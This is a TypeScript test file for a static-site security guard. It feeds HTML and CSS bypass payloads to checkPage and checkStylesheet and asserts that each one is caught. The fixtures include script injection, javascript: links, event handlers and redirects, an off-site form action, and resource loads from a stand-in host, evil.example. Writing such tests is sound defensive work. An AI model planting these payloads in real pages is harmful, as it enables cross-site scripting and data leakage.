// The built-site guard (P0-30): a clean page and stylesheet pass, and every bypass found in the
// security reviews of PR #82 fails. Each payload is a fixture here, so a regression fails CI.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { checkPage, checkStylesheet, SECURITY_LINK } from '../src/lib/dist-check.ts';

const required = {
  disclaimer: 'This material teaches software design.',
  trademark: 'Product names are trademarks of their owners. Inclusion is not endorsement.',
};

const HEAD =
  '<meta charset="utf-8"><title>T</title><link rel="icon" href="/favicon.svg" type="image/svg+xml">' +
  '<script src="/_astro/theme-init.js"></script><link rel="stylesheet" href="/_astro/site.css">';
const FOOTER =
  `<footer><aside data-disclaimer><p>${required.disclaimer}</p></aside>` +
  `<p data-trademark>${required.trademark}</p>` +
  `<a href="${SECURITY_LINK}">Security policy</a><a href="https://github.com/x">Source</a></footer>`;

function page(head = '', body = '', footer = FOOTER): string {
  return (
    `<!DOCTYPE html><html lang="en"><head>${HEAD}${head}</head><body>` +
    `<a class="skip-link" href="#main">Skip</a><main id="main">${body}<a href="../b1/">B1</a></main>` +
    `${footer}<script type="module" src="/_astro/switch.js"></script></body></html>`
  );
}

void test('a clean page passes', () => {
  assert.deepEqual(checkPage(page(), required, 'en/index.html'), []);
});

// [name, head HTML, body HTML]. Each must produce at least one problem.
const PAYLOADS: [string, string, string][] = [
  ['unquoted external script src', '<script src=https://evil.example/x.js></script>', ''],
  ['single-quoted external script src', "<script src='//evil.example/x.js'></script>", ''],
  ['inline script', '<script>alert(1)</script>', ''],
  ['data: script', '<script src="data:text/javascript,alert(1)"></script>', ''],
  ['script with src and inline content', '<script src="/a.js">alert(1)</script>', ''],
  [
    'img srcset later candidate',
    '',
    '<img src="/a.png" srcset="/a.png 1x, https://evil.example/b.png 2x">',
  ],
  [
    'source srcset later candidate',
    '',
    '<picture><source srcset="/a.png 1x, https://evil.example/b.png 2x"></picture>',
  ],
  ['unquoted preload', '<link rel=preload href=https://evil.example/f.woff2>', ''],
  [
    'fake canonical through title',
    '<link rel="stylesheet" title=\' rel="canonical"\' href="https://evil.example/a.css">',
    '',
  ],
  ['external canonical', '<link rel="canonical" href="https://evil.example/">', ''],
  ['style element with solidus', '<style/>p{color:red}</style>', ''],
  ['style element', '<style>p{}</style>', ''],
  ['style attribute with solidus', '', '<p/style="color:red">x</p>'],
  ['style attribute', '', '<p style="color:red">x</p>'],
  ['event handler with solidus', '', '<img/src="/x"/onerror=alert(1)>'],
  ['event handler', '', '<div onclick="x()">x</div>'],
  ['SVG image href', '', '<svg><image href="https://evil.example/i.png"></image></svg>'],
  ['SVG use href', '', '<svg><use href="https://evil.example/s.svg#a"></use></svg>'],
  ['SVG use xlink:href', '', '<svg><use xlink:href="https://evil.example/s.svg#a"></use></svg>'],
  ['video poster', '', '<video poster="https://evil.example/p.png"></video>'],
  ['input type=image', '', '<input type=image src="https://evil.example/i.png">'],
  ['unquoted object data', '', '<object data=https://evil.example/o></object>'],
  ['base href', '<base href="https://evil.example/">', ''],
  [
    'external meta refresh',
    '<meta http-equiv="refresh" content="0;url=https://evil.example/">',
    '',
  ],
  [
    'quoted external meta refresh',
    '<meta http-equiv="refresh" content="0; URL=\'//evil.example/\'">',
    '',
  ],
  [
    'iframe srcdoc with encoded script',
    '',
    '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>',
  ],
  ['entity-encoded javascript: link', '', '<a href="&#106;avascript:alert(1)">x</a>'],
  ['javascript: link with tab', '', '<a href="java&#9;script:alert(1)">x</a>'],
  ['data: link', '', '<a href="data:text/html,x">x</a>'],
  ['form action off-site', '', '<form action="https://evil.example/"><input name="a"></form>'],
  ['template element', '', '<template><img src="https://evil.example/x"></template>'],
  ['unknown attribute', '', '<div foo="bar">x</div>'],
];

for (const [name, head, body] of PAYLOADS) {
  void test(`the guard catches: ${name}`, () => {
    const problems = checkPage(page(head, body), required, 'en/index.html');
    assert.ok(problems.length > 0, `no problem reported for ${name}`);
  });
}

void test('the required footer items must be real elements, not comments', () => {
  const commented = `<!-- <aside data-disclaimer>${required.disclaimer}</aside> <p data-trademark>${required.trademark}</p> <a href="${SECURITY_LINK}">Security policy</a> -->`;
  const problems = checkPage(page('', '', commented), required, 'en/index.html');
  assert.ok(problems.includes('does not carry the disclaimer'));
  assert.ok(problems.includes('does not carry the trademark line'));
  assert.ok(problems.includes('has no link to SECURITY.md'));
});

void test('the required items fail when missing, and in the wrong element', () => {
  const plain = `<p>${required.disclaimer} ${required.trademark}</p>`;
  const problems = checkPage(page('', '', plain), required, 'en/index.html');
  assert.ok(problems.includes('does not carry the disclaimer'));
  assert.ok(problems.includes('does not carry the trademark line'));
  assert.ok(problems.includes('has no link to SECURITY.md'));
  const noSkip = page().replace('class="skip-link" ', '');
  assert.ok(checkPage(noSkip, required).includes('has no skip link'));
  const noLang = page().replace(' lang="en"', '');
  assert.ok(checkPage(noLang, required).includes('has no lang on <html>'));
});

void test('a clean stylesheet passes', () => {
  assert.deepEqual(checkStylesheet('a{color:var(--x)} b{background:url(/_astro/a.png)}'), []);
  assert.deepEqual(checkStylesheet('b{background:url(a.png)}', '_astro/site.css'), []);
});

const CSS_PAYLOADS: [string, string][] = [
  ['@import off-site', '@import url("https://evil.example/font.css"); a{color:red}'],
  ['@import on-site', "@import 'other.css'; a{color:red}"],
  ['background url off-site', 'a{background:url(https://evil.example/t.png)}'],
  ['protocol-relative url', 'a{background:url(//evil.example/t.png)}'],
  ['escaped url function', 'a{background:u\\72l(https://evil.example/t.png)}'],
  ['image-set string', 'a{background-image:image-set("https://evil.example/i.png" 1x)}'],
  ['font-face src', '@font-face{font-family:x;src:url(https://evil.example/f.woff2)}'],
  ['data: url', 'a{mask:url(data:image/svg+xml,abc)}'],
];

for (const [name, css] of CSS_PAYLOADS) {
  void test(`the stylesheet guard catches: ${name}`, () => {
    assert.ok(checkStylesheet(css).length > 0, `no problem reported for ${name}`);
  });
}
